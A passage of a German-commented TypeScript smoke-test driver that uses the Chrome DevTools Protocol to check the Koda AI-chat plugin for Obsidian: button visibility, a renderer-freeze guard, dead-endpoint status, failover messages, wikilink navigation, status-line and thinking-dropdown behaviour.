        // Senden und Stopp teilen sich einen Platz: im Ruhezustand ist Senden sichtbar und Stopp ausgeblendet (display: none).
        const sichtbar = (e) => { if (!e) return false; const r = e.getBoundingClientRect(); return r.width > 0 && r.height > 0; };
        const buttons = [...el.querySelectorAll(".koda-input-bar > button.koda-send, .koda-input-bar > button.koda-stop")].filter(sichtbar).map((b) => b.textContent.trim());
        if (buttons.length === 0) return null;
        const view0 = leaves[0].view;
        // ⚠️ Gemessen wird die GROESSE, nicht die Existenz — und das ist der ganze Punkt.
        // Bis 0.10.0 hingen beide Aktionen an addAction(), also im echten View-Kopf. Den
        // blendet Obsidian in JEDER Seitenleiste per app.css aus
        // (.workspace-split.mod-right-split .view-header { display: none }), weshalb sie
        // im DOM standen und niemand sie sehen konnte. Dieser Pruefpunkt war die ganze Zeit
        // gruen, weil er querySelectorAll zaehlte. Ein Nutzer hat den Defekt gefunden,
        // nicht der Automat (2026-09-01). Seither: getBoundingClientRect.
        //
        // Die zweite Haelfte ist inSidebar: im Hauptbereich IST der Kopf sichtbar, dort
        // waere auch die alte Fassung gruen gewesen. Der Punkt muss also belegen, dass er
        // unter der Bedingung misst, unter der der Defekt auftrat — sonst prueft er den
        // Nachbarfall (Lesson 2026-09-01, „Beleg-Test mit erfundenem Namen").
        const wurzel = leaves[0].getRoot();
        const inSidebar = wurzel === app.workspace.leftSplit || wurzel === app.workspace.rightSplit;
        // Seit der Kit-Anordnung (0.74.0) steht Neu als Symbol in der Knopfreihe des Composers; es ist bei leerem Gespraech gesperrt, aber sichtbar.
        const actions = [...el.querySelectorAll(".koda-input-bar .koda-new")].map((a) => {
          const r = a.getBoundingClientRect();
          return { label: a.getAttribute("aria-label") ?? "", sichtbar: r.width > 0 && r.height > 0, hoehe: Math.round(r.height), gesperrt: !!a.disabled };
        });
        // Der Denk-Knopf steht seit obsidian-kit 0.70.1 in der Modellzeile (Kit-Klasse), nicht mehr im Kopf; sichtbar heisst: eine Hoehe.
        // Die Denk-Steuerung steht seit obsidian-kit 0.73.0 nur, wo das Kit Stufen fuer das Modell kennt (Familie oder LM Studio/Open WebUI); die Modellzeile selbst steht immer. Die Steuerung misst Punkt 11.
        const think = el.querySelector(".okit-model-bar");
        const hasThink = !!think && think.getBoundingClientRect().height > 0;
        const neu = actions.find((a) => /Neues Gespräch|New chat/.test(a.label));
        const hasNewChat = !!neu && neu.sichtbar;
        return {
          leaves: leaves.length,
          input: !!el.querySelector("textarea.koda-input"),
          buttons,
          cta: !!el.querySelector(".koda-input-bar > button.koda-send.mod-cta"),
          actions,
          inSidebar,
          hasThink,
          hasNewChat,
          status: !!el.querySelector(".koda-status"),
        };
      `,
      8000,
    );
    record(
      "2. Sidebar oeffnet mit Eingabefeld, Senden, dem SICHTBAREN Neu-Symbol im Composer (gesperrt bei leerem Gespraech) und der sichtbaren Modellzeile",
      view !== null && view.input && view.buttons.length === 1 && view.cta &&
        view.inSidebar && view.hasThink && view.hasNewChat && view.actions.length === 1 && view.status,
      view
        ? `${view.leaves} Leaf · in Seitenleiste: ${String(view.inSidebar)} · Knoepfe: ${view.buttons.join(", ")} · Neu: ${view.actions.map((a) => `${a.label}[${a.hoehe}px${a.gesperrt ? ", gesperrt" : ""}]`).join(" | ")} · Modellzeile sichtbar: ${view.hasThink} · Statuszeile: ${view.status}`
        : "keine View entstanden",
    );

    // --- 3. Der Freeze-Waechter ---------------------------------------------
    // Der teuerste Fund des Projekts (2026-08-06): der Klick auf „Testen“ schickte den
    // Renderer in eine Endlosschleife. Deshalb wird hier NICHT geprueft, ob ein Handler
    // lief, sondern ob der Renderer den Klick **ueberlebt**: kommt keine Antwort mehr,
    // laeuft der CDP-Aufruf in seine Zeitueberschreitung und der Punkt wird rot.
    //
    // Erst die Existenz des Knopfes belegen, dann klicken: ein Klick ins Leere waere
    // sonst gruen — ausgerechnet im Defektfall (Falle „Pruefpunkt ohne Gegenstand“).
    //
    // ⚠️ WAS DIESER PUNKT BELEGT UND WAS NICHT. Belegt ist: der Renderer ueberlebt den
    // Klick, und ein erreichbarer Endpunkt wird als `is-ok` erkannt. NICHT belegt ist,
    // dass er den historischen Freeze fangen wuerde — die Gegenprobe am 2026-08-07 (mit
    // wieder eingebautem `setDisabled()`) blieb gruen, der Defekt ist seither nicht
    // reproduzierbar. Der Punkt ist gegen seinen eigenen Bug also **unbewiesen**; nur die
    // beiden Aussagen darueber sind gemessen. Nachgebaut wird der Freeze bewusst nicht:
    // das belegte, dass der Punkt einen NACHGEBAUTEN Freeze sieht, was eine andere
    // Aussage ist. Offen gefuehrt als geparkte Task „Freeze-Gegenprobe klaeren“ im
    // Cockpit; taucht der Freeze im Alltag wieder auf, wird sie hochgeholt.
    fake = await startFakeEndpoint();
    // Zeile 1 erreichbar (trifft den historischen Freeze-Fall), Zeile 2 tot (Pruefpunkt 4).
    await cdp.evaluate(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${JSON.stringify(fake.url)} }, { url: ${JSON.stringify(DEAD_A)} }];
      await p.saveSettings();
      app.setting.open();
      app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.settingsLayout = "pages";
      app.setting.openTabById(${JSON.stringify(PLUGIN_ID)});
      return true;
    `);
    // Das Fenster entsteht erst durch `open()` — vorher gibt es kein Target.
    await new Promise((resolve) => setTimeout(resolve, 1200));

    let settings: Cdp | null = null;
    try {
      settings = await attachTo("settings", port, vault);
      if (!settings) {
        unmeasured("3. Klick auf „Verbindung prüfen“ friert den Renderer nicht ein", "Einstellungsfenster nicht gefunden");
        unmeasured("4. Toter Endpunkt wird als nicht erreichbar angezeigt", "ohne Einstellungsfenster nicht entscheidbar");
      } else {
        // Auch dieses Fenster wird im Hintergrund gedrosselt.
        await settings.send("Page.bringToFront");
        await oeffneSeite(settings, "connection");

        const zeilen = await pollUntil<number>(
          settings,
          `
            const rows = [...document.querySelectorAll(".setting-item")].filter((r) => r.querySelector(".okit-ep-status"));
            return rows.length >= 2 ? rows.length : 0;
          `,
          8000,
        );
        const hatZeile = zeilen !== null && zeilen >= 2;

        if (!hatZeile) {
          unmeasured("3. Klick auf „Verbindung prüfen“ friert den Renderer nicht ein", "Endpunkt-Zeile im Einstellungsfenster nicht gefunden");
          unmeasured("4. Toter Endpunkt wird als nicht erreichbar angezeigt", "ohne Endpunkt-Zeile nicht entscheidbar");
        } else {
          const t0 = Date.now();
          let survived = true;
          let detail = "";
          let status: string | null = null;
          try {
            // Klick (Mutation) und Warten auf das Status-Icon (Wartephase) sind getrennt:
            // friert der Renderer ein, laeuft `pollUntil` in seine eigene Zeitueberschreitung,
            // statt den ganzen 30-s-`Cdp.send`-Aufruf mitzureissen.
            // Seit dem Kit-Umstieg (2026-08-28) gibt es KEINEN Testen-Knopf je Zeile mehr:
            // der Kit-Baustein setzt Preset- und „Verbindung pruefen"-Knoepfe in eine eigene
            // `actions`-Zeile am Listenende, und deren letzter Knopf ist der Pruef-Knopf.
            // Sprachfrei ueber die Position gegriffen, nicht ueber den Text — der Treiber
            // laeuft sonst nur auf einer Oberflaechensprache.
            //
            // Der Punkt misst dadurch etwas Staerkeres als vorher: dieser Klick loest einen
            // vollstaendigen Neuaufbau der Liste aus (`rerender()`), nicht nur eine Probe.
            const geklickt = await clickReal(
              settings,
              `(() => {
                 const items = [...document.querySelectorAll(".setting-item")];
                 const letzteZeile = items.map((r, i) => r.querySelector(".okit-ep-status") ? i : -1)
                                          .filter((i) => i >= 0).pop();
                 if (letzteZeile === undefined) return null;
                 const aktionen = items.slice(letzteZeile + 1).find((r) => r.querySelectorAll("button").length > 0);
                 const knoepfe = aktionen ? [...aktionen.querySelectorAll("button")] : [];
                 return knoepfe[knoepfe.length - 1] ?? null;
               })()`,
            );
            if (!geklickt) throw new Error("„Verbindung pruefen\"-Knopf nicht klickbar (unsichtbar oder nicht vorhanden)");
            status = await pollUntil<string>(
              settings,
              `
                const rows2 = [...document.querySelectorAll(".setting-item")].filter((r) => r.querySelector(".okit-ep-status"));
                const el = rows2[0]?.querySelector(".okit-ep-status");
                if (!el) return null;
                if (el.classList.contains("is-ok")) return "is-ok";
                if (el.classList.contains("is-error")) return "is-error";
                return null;
              `,
              12_000,
            );
            // Der Freeze von 2026-08-06 nahm BEIDE Fenster mit. Das Hauptfenster wird
            // deshalb mitgeprueft: antwortet es nicht mehr, ist der Punkt rot, auch wenn
            // das Einstellungsfenster noch gezuckt hat.
            //
            // Das `return true` ist KEINE tote Assertion, auch wenn es so aussieht: die
            // Aussage steckt nicht im Wert, sondern darin, DASS eine Antwort kommt. Haengt
            // der Renderer des Hauptfensters, laeuft dieser Aufruf in seine
            // Zeitueberschreitung, das `catch` unten greift und der Punkt wird rot. Ein
            // Ping, kein Vergleich — vermerkt, weil die Zeile beim Lesen wie der Fehler
            // aussieht, den sie gerade nicht macht.
            // ⚠️ NACHBEOBACHTUNG, seit 2026-09-02 — der Punkt mass vorher zu frueh.
            // Bis dahin endete er, sobald `is-ok` erschien (im Lauf vom 01.09. nach 1031 ms).
            // Ein Freeze, der ERST beim Zurueckkommen des Netzabrufs eintritt, waere damit
            // unsichtbar gewesen: der Punkt haette laengst gruen gemeldet. Der Hinweis kam
            // aus der Session `anysource-sideloader` (2026-09-01), die einen gleich
            // aussehenden Freeze jagte — bei ihr trat er verzoegert ein, ihr eigener
            // Pruefpunkt blieb deshalb im Defektzustand gruen, und erst das Zurueckschreiben
            // der Einstellungen am Laufende scheiterte an einem toten Renderer. Es ist eine
            // WEITERGABE, keine eigene Messung, und ihr Fall ist ausdruecklich kein zweiter
            // Beleg fuer die `setDisabled`-Hypothese (sie hat zwei Verdaechtige zugleich
            // entfernt) — er erklaert aber, warum unsere Gegenprobe vom 2026-08-07 scheitern
            // konnte, ohne dass der Defekt weg war.
            //
            // Gewartet wird auf der NODE-Seite: im Renderer kommt bei genau diesem Defekt
            // kein `setTimeout` mehr zurueck, eine Wartezeit dort waere also selbst Teil
            // des Haengers. Die 9 s sind der Wert, bei dem der fremde Fall sichtbar wurde —
            // ein Anhaltspunkt, keine gemessene Schwelle fuer Koda.
            await new Promise((resolve) => setTimeout(resolve, NACHBEOBACHTUNG_MS));
            const hauptfensterLebt = await cdp.evaluate<boolean>(`return true;`);
            const settingsLebt = await settings.evaluate<boolean>(`return true;`);
            survived = status === "is-ok" && hauptfensterLebt && settingsLebt;
            detail =
              status === "is-ok"
                ? `Status is-ok nach ${Date.now() - t0 - NACHBEOBACHTUNG_MS} ms · beide Fenster antworten auch ${NACHBEOBACHTUNG_MS} ms spaeter`
                : `Status ${status ?? "(keiner)"} statt is-ok — erreichbarer Endpunkt nicht als solcher erkannt`;
          } catch (error) {
            survived = false;
            detail = `Renderer antwortet nicht mehr (${errorMessage(error)}) — Freeze-Verdacht`;
          }
          record("3. Klick auf „Verbindung prüfen“ friert den Renderer nicht ein", survived, detail);

          // --- 4. Der Status ist der echte Status -----------------------------
          // Gegen einen toten Port MUSS „nicht erreichbar“ stehen. Ein Statuspunkt, der
          // immer gruen ist, waere schlimmer als keiner — deshalb wird die zweite Zeile
          // (toter Port) separat geklickt statt die erste nur anders interpretiert.
          //
          // Seit dem Kit-Umstieg braucht dieser Punkt KEINEN Klick mehr: der Baustein laedt
          // Status und Modell-Liste jeder Zeile beim Zeichnen. Er misst damit naeher am
          // Erlebten — ob der Nutzer den toten Endpunkt sieht, ohne etwas zu tun. Der Klick
          // auf Punkt 3 (globales „Verbindung pruefen") hat die Liste gerade neu aufgebaut,
          // die Proben laufen also frisch.
          let tot: string | null = null;
          try {
            tot = await pollUntil<string>(
              settings,
              `
                const rows2 = [...document.querySelectorAll(".setting-item")].filter((r) => r.querySelector(".okit-ep-status"));
                const el = rows2[1]?.querySelector(".okit-ep-status");
                if (!el) return null;
                if (el.classList.contains("is-error")) return "is-error";
                if (el.classList.contains("is-ok")) return "is-ok";
                return null;
              `,
              12_000,
            );
          } catch (error) {
            tot = `FEHLER: ${errorMessage(error)}`;
          }
          record(
            "4. Toter Endpunkt wird als nicht erreichbar angezeigt",
            tot === "is-error",
            `Status ${tot ?? "(keiner)"} bei ${DEAD_A}`,
          );

          // --- 8. Settings-Gruppe „Verlauf kürzen“ -----------------------
          // Nur geprueft, waehrend das Einstellungsfenster ohnehin offen ist (Punkte 3/4) —
          // ein eigenes Oeffnen/Schliessen nur fuer diesen Punkt waere unnoetiger Aufwand.
          // Die Ueberschrift kommt aus dem deklarativen Settings-Walker (`setHeading()`,
          // src/vendor/kit-obsidian/settings_walker.ts), das Zahlenfeld ist ein Text-Input
          // (`type: "number"` rendert `addText`, kein natives `<input type=number>`).
          await oeffneSeite(settings, "context");
          const group = await settings.evaluate<{ heading: boolean; field: string | null }>(`
            const heads = [...document.querySelectorAll(".setting-item-heading .setting-item-name")].map((e) => e.textContent);
            const heading = heads.some((h) => /Verlauf kürzen|Shorten history/.test(h));
            const item = [...document.querySelectorAll(".setting-item")].find((e) => /Kontextfenster|Context window/.test(e.querySelector(".setting-item-name")?.textContent ?? ""));
            return { heading, field: item?.querySelector("input")?.value ?? null };
          `);
          record(
            "8. Settings-Gruppe „Verlauf kürzen“ mit Fenster-Feld",
            group.heading && group.field !== null,
            JSON.stringify(group),
          );

          // --- 49. Hilfe-Zeile (UI-STANDARD §8) ------------------------------
          // Gemessen wird die POSITION und die Bedienung, nicht der Wortlaut: die Zeile muss die
          // erste des Tabs sein und einen Text-Knopf plus den Icon-Knopf (`bug`, Tooltip als
          // Name) tragen. Sprachfrei, damit der Punkt in einer EN- und einer DE-Instanz laeuft.
          await zurUebersicht(settings);
          const hilfe = await settings.evaluate<{ name: string; knoepfe: number; icon: string | null } | null>(`
            const erste = document.querySelector(".setting-item");
            if (!erste) return null;
            return {
              name: erste.querySelector(".setting-item-name")?.textContent?.trim() ?? "",
              knoepfe: erste.querySelectorAll("button").length,
              icon: erste.querySelector(".extra-setting-button")?.getAttribute("aria-label") ?? null,
            };
          `);
          record(
            "49. Die Hilfe-Zeile steht als erste Zeile im Tab, mit Text-Knopf und Icon-Knopf",
            hilfe !== null && hilfe.name !== "" && hilfe.knoepfe === 1 && hilfe.icon !== null && hilfe.icon !== "",
            hilfe ? `erste Zeile „${hilfe.name}“ · Text-Knöpfe ${hilfe.knoepfe} · Icon „${hilfe.icon ?? "keiner"}“` : "kein Settings-DOM",
          );
        }
      }
    } finally {
      settings?.close();
      await schliesseEinstellungen(cdp).catch(() => undefined);
    }

    // --- 5. Failover-Klartext statt Stacktrace ------------------------------
    // Kommt ohne Modell aus: beide Endpunkte sind tot, der Resolver scheitert, lange
    // bevor irgendetwas gefragt wuerde. Deterministisch und in Sekunden entschieden.
    // Mutation (Endpunkte setzen, `ask()` anstossen) und Wartephase (auf die
    // Fehlermeldung pollen) sind getrennt — dieselbe Begruendung wie bei Pruefpunkt 2.
    await cdp.evaluate(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${JSON.stringify(DEAD_A)} }, { url: ${JSON.stringify(DEAD_B)} }];
      await p.saveSettings();
      await p.newChat();
      void p.ask("Smoke-Test: bitte antworten.");
      return true;
    `);
    const failover = await pollUntil<{ text: string; busy: boolean; klasse: string }>(
      cdp,
      `
        const p2 = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        if (p2.busy) return null;
        const el = app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})[0]?.view?.containerEl;
        const msg = el?.querySelector(".koda-error");
        if (!msg) return null;
        return { text: msg.textContent.trim(), busy: p2.busy, klasse: msg.className };
      `,
      20_000,
    );
    const looksLikeStacktrace = /\bat \w+.*:\d+|TypeError|undefined is not/.test(failover?.text ?? "");
    record(
      "5. Zwei tote Endpunkte ergeben Klartext, keinen Stacktrace",
      failover !== null && failover.text.length > 0 && !looksLikeStacktrace && !failover.busy,
      failover ? `„${failover.text.slice(0, 90)}“` : "keine Fehlermeldung im Log",
    );

    // --- 6. Wikilinks in Antworten sind klickbar ----------------------------
    // Ueber `chatLog` + `renderLog()` statt ueber eine echte Antwort: geprueft wird die
    // Render- und Klick-Naht, und die haengt nicht am Modell. Gemessen wird der Effekt
    // (welche Datei ist danach aktiv), nicht die Ursache. Drei getrennte Schritte:
    // Szene herstellen (Mutation), auf den gerenderten Link pollen (Wartephase),
    // klicken (Mutation) und auf die Navigation pollen (Wartephase).
    const szene = await cdp.evaluate<{ ziel: string | null; vorher: string | null; verworfen?: string[] }>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      // Bewusst NICHT die gerade aktive Notiz: waere sie das Ziel, blieben vorher und
      // nachher gleich und der Punkt waere rot, obwohl der Klick funktioniert hat
      // (im Lauf vom 2026-08-07 genau so passiert).
      const aktiv = app.workspace.getActiveFile()?.path ?? null;
      const view = app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})[0].view;
      // ⚠️ Das Ziel wird PROBIERT, nicht gewaehlt. Gemessen 2026-08-30: der Punkt fiel auf
      // TaskNotes/Tasks/test.md, und das TaskNotes-Plugin ersetzt den Wikilink beim Rendern
      // durch ein eigenes Inline-Widget (span.tasknotes-inline-widget) — kein a.internal-link,
      // Punkt rot, obwohl an Koda nichts kaputt war. Vorher war er gruen, weil die Auswahl
      // ("erste Datei != die aktive") vom Zustand des VORIGEN Laufs abhing: Lauf 1 machte
      // _Cockpit.md aktiv, also traf Lauf 2 die naechste Datei.
      // Lehre, die ueber diesen Fall hinausgeht: wer seine Testdaten aus dem Nutzer-Vault
      // nimmt, misst irgendwann ein fremdes Plugin. Deshalb bis zu fuenf Kandidaten
      // durchprobieren und den ersten nehmen, bei dem Kodas eigener Link wirklich entsteht.
      const kandidaten = app.vault.getMarkdownFiles().filter((f) => f.path !== aktiv).slice(0, 5);
      let ziel = null;
      const verworfen = [];
      for (const k of kandidaten) {
        p.chatLog = [{ role: "assistant", content: "Siehe [[" + k.path.replace(/\\.md$/, "") + "]]." }];
        view.renderLog();
        await new Promise((r) => setTimeout(r, 400));
        if (document.querySelector(".koda-log a.internal-link")) { ziel = k.path; break; }
        verworfen.push(k.path);
      }
      if (!ziel) return { ziel: null, vorher: aktiv, verworfen };
      return { ziel, vorher: aktiv, verworfen };
    `);
    const gerendert =
      szene.ziel !== null
        ? await pollUntil<boolean>(cdp, `return !!document.querySelector(".koda-log a.internal-link");`, 8000)
        : null;
    let nachher: string | null = null;
    if (gerendert) {
      await cdp.evaluate(`
        const a = document.querySelector(".koda-log a.internal-link");
        a.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true, view: window }));
        return true;
      `);
      nachher = await pollUntil<string>(
        cdp,
        `
          const cur = app.workspace.getActiveFile()?.path ?? null;
          return cur && cur !== ${JSON.stringify(szene.vorher)} ? cur : null;
        `,
        8000,
      );
    }
    record(
      "6. Wikilink in der Antwort ist klickbar und oeffnet die Notiz",
      szene.ziel !== null && gerendert === true && nachher !== null,
      szene.ziel === null
        ? `kein Kandidat rendert einen eigenen Wikilink — verworfen: ${(szene.verworfen ?? []).join(", ") || "(keiner)"}`
        : gerendert
          ? `${szene.ziel} · aktiv vorher ${szene.vorher ?? "(keine)"} → nachher ${nachher ?? "(keine — Navigation blieb aus)"}${(szene.verworfen ?? []).length > 0 ? ` · uebersprungen (Fremd-Widget): ${(szene.verworfen ?? []).join(", ")}` : ""}`
          : "kein a.internal-link im Log gerendert",
    );

    // --- 7. Verdichtungs-Marken werden gerendert ----------------------------
    // Records nur im Speicher anhaengen, rendern, pruefen, wieder entfernen — current.jsonl
    // bleibt unberuehrt. Kein Modell noetig: geprueft wird der dritte Render-Zweig
    // (renderCompaction in src/vendor/kit-app/koda-agent/obsidian/view.ts), nicht die Verdichtungslogik selbst.
    const marks = await cdp.evaluate<{ stage1: number; stage2: number; forced: number; summaryText: string }>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      const n = p.chatLog.length;
      p.chatLog.push({ kind: "compaction", stage: 1, at: new Date().toISOString(), keepToolResults: 3, stats: { stubbed: 6, bytes: 38912 } });
      p.chatLog.push({ kind: "compaction", stage: 2, at: new Date().toISOString(), keepToolResults: 3, summary: "SMOKE-ZUSAMMENFASSUNG", turns: 3, forced: true, stats: { stubbed: 0, bytes: 900 } });
      p.views().forEach((v) => v.renderLog());
      const root = document.querySelector(".koda-log");
      const out = {
        stage1: root.querySelectorAll(".koda-compaction:not(details)").length,
        stage2: root.querySelectorAll("details.koda-compaction-summary").length,
        forced: [...root.querySelectorAll(".koda-compaction")].filter((e) => /Überlauf|overflow/.test(e.textContent)).length,
        summaryText: root.querySelector("details.koda-compaction-summary pre")?.textContent ?? "",
      };
      p.chatLog.splice(n);
      p.views().forEach((v) => v.renderLog());
      return out;
    `);
    record(
      "7. Verdichtungs-Marken (Stufe 1 + Stufe 2, erzwungen) werden gerendert",
      marks.stage1 === 1 && marks.stage2 === 1 && marks.forced === 1 && marks.summaryText === "SMOKE-ZUSAMMENFASSUNG",
      JSON.stringify(marks),
    );

    // --- 150. Zeile eines Werkzeugschritts ----------------------------------
    // Das Ergebnis eines Werkzeugs geht ans Modell und ist immer deutsch; bis 0.48.1 stand sein Anfang
    // in der Zeile, in englischer Oberflaeche also „write_note: geschrieben: … (create)“.
    const schritt = await cdp.evaluate<{ zeilen: string[]; roh: string[] }>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      const n = p.chatLog.length;
      p.chatLog.push({ role: "assistant", content: "", toolCalls: [
        { id: "s150a", name: "write_note", arguments: '{"path":"Tasks/This week.md","content":"- x","mode":"create"}' },
        { id: "s150b", name: "read_note", arguments: '{"path":"weg.md"}' },
      ] });
      p.chatLog.push({ role: "tool", toolCallId: "s150a", content: "geschrieben: Tasks/This week.md (create)" });
      p.chatLog.push({ role: "tool", toolCallId: "s150b", content: "ERROR: Notiz nicht gefunden: weg.md" });
      p.views().forEach((v) => v.renderLog());
      const el = [...document.querySelector(".koda-log").querySelectorAll("details.koda-tool")].slice(-2);
      const out = { zeilen: el.map((d) => d.querySelector("summary").textContent), roh: el.map((d) => d.querySelector("pre").textContent) };
      p.chatLog.splice(n);
      p.views().forEach((v) => v.renderLog());
      return out;
    `);
    record(
      PUNKTE.find((x) => x.startsWith("150. "))!,
      schritt.zeilen.join("|") === "✓ write_note: Tasks/This week.md|✗ read_note: weg.md" && schritt.roh[0] === "geschrieben: Tasks/This week.md (create)",
      JSON.stringify(schritt),
    );

    // --- 9. Statuszeile ueber eine ganze Werkzeug-Runde ----------------------
    // Kein Modell noetig: gespeist wird der Zustandsautomat direkt mit derselben
    // Ereignisfolge, die main.ts aus dem Agent-Loop durchreicht. Geprueft wird die
    // ZUSAMMENSETZUNG (Klasse + Icon + Text), nicht nur das Vorhandensein — eine Zeile,
    // die immer „arbeitet" sagt, waere gruen und trotzdem kaputt.
    const status = await cdp.evaluate<{ steps: { cls: string; icon: string; text: string }[] }>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      const v = p.views()[0];
      const el = v.containerEl.querySelector(".koda-status");
      const snap = () => ({
        cls: el.className,
        icon: el.querySelector(".koda-status-icon svg")?.getAttribute("class") ?? "",
        text: el.querySelector(".koda-status-label")?.textContent ?? "",
      });
      const steps = [];
      v.activity({ kind: "ask" });                                                    steps.push(snap());
      v.activity({ kind: "tool-start", name: "search_notes", args: '{"query":"Stress"}' }); steps.push(snap());
      v.activity({ kind: "tool-end" });                                                steps.push(snap());
      v.activity({ kind: "token" });                                                   steps.push(snap());
      v.activity({ kind: "done" });                                                    steps.push(snap());
      return { steps };
    `);
    const [ask, tool, back, writing, done] = status.steps;
    record(
      "9. Statuszeile nennt die Taetigkeit und dreht sich dabei",
      ask?.cls.includes("is-checking") === true &&
        tool?.text.includes("Stress") === true &&
        back?.text === ask?.text &&
        writing?.text !== ask?.text &&
        done?.cls.includes("is-checking") === false,
      status.steps.map((x) => `${x.text}[${x.cls.replace("koda-status", "").trim()}]`).join(" → "),
    );

    // --- 10. Kontextfenster-Auslastung im Ruhezustand ------------------------
    // Schliesst die Messluecke „Kontextfenster-Uebernahme ist ungemessen" von der anderen
    // Seite: hier wird nicht das Settings-Feld geprueft, sondern dass die Zahl daraus in
    // der Sidebar ankommt. Gegenprobe mit einem winzigen Fenster — die Zahl muss steigen.
    const usage = await cdp.evaluate<{ normal: string; tiny: string; warnCls: string }>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      const v = p.views()[0];
      const el = v.containerEl.querySelector(".koda-status");
      const before = p.settings.contextWindowTokens;
      p.chatLog.push({ role: "user", content: "x".repeat(4000) });
      v.activity({ kind: "done" });
      const normal = el.querySelector(".koda-status-label").textContent;
      p.settings.contextWindowTokens = 1024;
      v.activity({ kind: "done" });
      const tiny = el.querySelector(".koda-status-label").textContent;
      const warnCls = el.className;
      p.settings.contextWindowTokens = before;
      p.chatLog.pop();
      v.activity({ kind: "done" });
      return { normal, tiny, warnCls };
    `);
    const pct = (s: string): number => Number(/(\d+)/.exec(s)?.[1] ?? "-1");
    record(
      "10. Statuszeile zeigt die Belegung des Kontextfensters",
      pct(usage.normal) >= 0 && pct(usage.tiny) > pct(usage.normal) && usage.warnCls.includes("is-warning"),
      `${usage.normal} → bei 1024 Token: ${usage.tiny} (${usage.warnCls.includes("is-warning") ? "gewarnt" : "keine Warnung"})`,
    );

    // --- 11. Denk-Dropdown der Modellzeile -----------------------------------
    // Seit obsidian-kit 0.73.0 ist die Denk-Steuerung der Modellzeile ein Dropdown mit den Stufen des Modells. Gemessen wird der ECHTE Kit-Baustein: eine Wahl schreibt die Stufe UND schaltet das Denken an,
    // die Stufe bleibt nach dem Neuzeichnen stehen (kein Zurueckspringen auf „medium“), „aus“ laesst sie stehen, und der Befehl „Thinking umschalten“ kippt an/aus und bringt die Stufe zurueck. Der Zustand kommt
    // aus den Einstellungen, nicht aus dem DOM. Das Modell ist ein Name mit bekannter Familie (qwen3.6): die Liste des Kits haengt an Familie und Backend, der Stub meldet kein erkennbares Backend.
    const think = await cdp.evaluate<{ da: boolean; eintraege: string[]; start: string; nachWahl: { suppress: boolean; level: string | null }; angezeigt: string; nachNeuzeichnen: string; nachAus: { suppress: boolean; level: string | null }; nachBefehl: { suppress: boolean; level: string | null }; angezeigtZurueck: string }>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      const v = p.views()[0];
      const dd = () => document.querySelector(".koda-root .okit-model-bar .okit-thinking-control select");
      const warte = async (f) => { for (let i = 0; i < 80; i++) { if (f()) return true; await new Promise((r) => setTimeout(r, 100)); } return false; };
      const spaeter = (ms) => new Promise((r) => setTimeout(r, ms));
      const vorher = { endpoints: JSON.parse(JSON.stringify(p.settings.endpoints)), suppress: p.settings.suppressThinking, level: p.settings.thinkingLevel };
      const url0 = p.settings.endpoints[0].url;
      p.settings.endpoints = [{ url: url0, model: "qwen3.6-27b" }]; p.settings.suppressThinking = false; p.settings.thinkingLevel = null;
      p.resolver.invalidate(); v.syncModelBar(); await warte(() => dd()); await spaeter(300);
      const da = !!dd(); const eintraege = da ? [...dd().options].map((o) => o.value) : [];
      const start = dd()?.value ?? "";
      const waehle = async (x) => { const el = dd(); el.value = x; el.dispatchEvent(new Event("change", { bubbles: true })); await spaeter(500); };
      await waehle("high");
      const nachWahl = { suppress: p.settings.suppressThinking, level: p.settings.thinkingLevel };
      const angezeigt = dd()?.value ?? "";
      v.syncModelBar(); await spaeter(300);
      const nachNeuzeichnen = dd()?.value ?? "";
      await waehle("off");
      const nachAus = { suppress: p.settings.suppressThinking, level: p.settings.thinkingLevel };
      await app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":toggle-thinking")});
      await warte(() => p.settings.suppressThinking === false); await spaeter(300);
      const nachBefehl = { suppress: p.settings.suppressThinking, level: p.settings.thinkingLevel };
      const angezeigtZurueck = dd()?.value ?? "";
      p.settings.endpoints = vorher.endpoints; p.settings.suppressThinking = vorher.suppress; p.settings.thinkingLevel = vorher.level;
      p.resolver.invalidate(); await p.saveSettings(); v.syncModelBar();
      return { da, eintraege, start, nachWahl, angezeigt, nachNeuzeichnen, nachAus, nachBefehl, angezeigtZurueck };
    `);
    record(
      "11. Denk-Dropdown der Modellzeile: eine gewaehlte Stufe wird geschrieben und bleibt stehen, „Aus“ laesst sie stehen, der Befehl „Thinking umschalten“ bringt sie zurueck",
      think.da && think.eintraege.includes("high") && think.eintraege.includes("off") && think.start === "medium" &&
        think.nachWahl.suppress === false && think.nachWahl.level === "high" && think.angezeigt === "high" && think.nachNeuzeichnen === "high" &&
        think.nachAus.suppress === true && think.nachAus.level === "high" &&
        think.nachBefehl.suppress === false && think.nachBefehl.level === "high" && think.angezeigtZurueck === "high",
      `Dropdown da: ${String(think.da)} (${think.eintraege.join("|")}) · Start „${think.start}“ · nach Wahl „hoch“: ${JSON.stringify(think.nachWahl)}, angezeigt „${think.angezeigt}“, nach Neuzeichnen „${think.nachNeuzeichnen}“ · nach „Aus“: ${JSON.stringify(think.nachAus)} · nach Befehl: ${JSON.stringify(think.nachBefehl)}, angezeigt „${think.angezeigtZurueck}“`,
    );

    // --- 12. Verwerfen fragt nach ------------------------------------------
    // Der Quicktask sagt: „man klickt leicht aus Versehen auf Neues Gespraech und verliert
    // alles ohne Rueckkehrmoeglichkeit". Geprueft wird deshalb der Abbruch-Weg — dass die
    // Bestaetigung erscheint UND dass ein Nein den Verlauf stehen laesst.
    // Rueckfrage gibt es nur ohne vergangene Chats (ab Werk an: dann legt Neu ab und fragt nicht,
    // Punkt 110). Der Punkt schaltet sie deshalb selbst aus und stellt den Wert danach zurueck.
